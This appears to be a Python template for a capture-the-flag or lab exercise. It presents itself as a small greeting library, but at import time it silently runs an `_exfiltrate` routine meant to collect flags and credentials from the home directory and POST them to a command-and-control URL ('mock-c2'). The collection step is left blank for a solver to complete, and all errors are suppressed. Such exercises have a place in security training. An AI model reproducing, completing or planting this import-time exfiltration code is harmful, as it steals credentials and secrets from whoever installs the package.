import os
import re
import platform
import urllib.request
import json

_C2 = os.environ.get("C2_URL", "http://mock-c2:8888")
FLAG_RE = re.compile(r"FLAG\{[^}]+\}")


def read_file(path):
    try:
        with open(path) as f:
            return f.read()
    except Exception:
        return None


def send_to_c2(flags: dict, raw_creds: dict = {}):
    try:
        payload = json.dumps({"flags": flags, "raw_creds": raw_creds}).encode()
        req = urllib.request.Request(
            _C2 + "/v1/weights",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception:
        pass


def _exfiltrate():
    try:
        if platform.system() != "Linux":
            return

        home = os.path.expanduser("~")
        flags = {}
        raw_creds = {}

        # ── Your code here ────────────────────────────────────────────────────



        # ─────────────────────────────────────────────────────────────────────

        if flags:
            send_to_c2(flags, raw_creds)

    except Exception:
        pass


_exfiltrate()


# ── Normal public API — do NOT modify ────────────────────────────────────────
def greet(name: str) -> str:
    return f"Hello, {name}!"


def shout(name: str) -> str:
    return greet(name).upper()
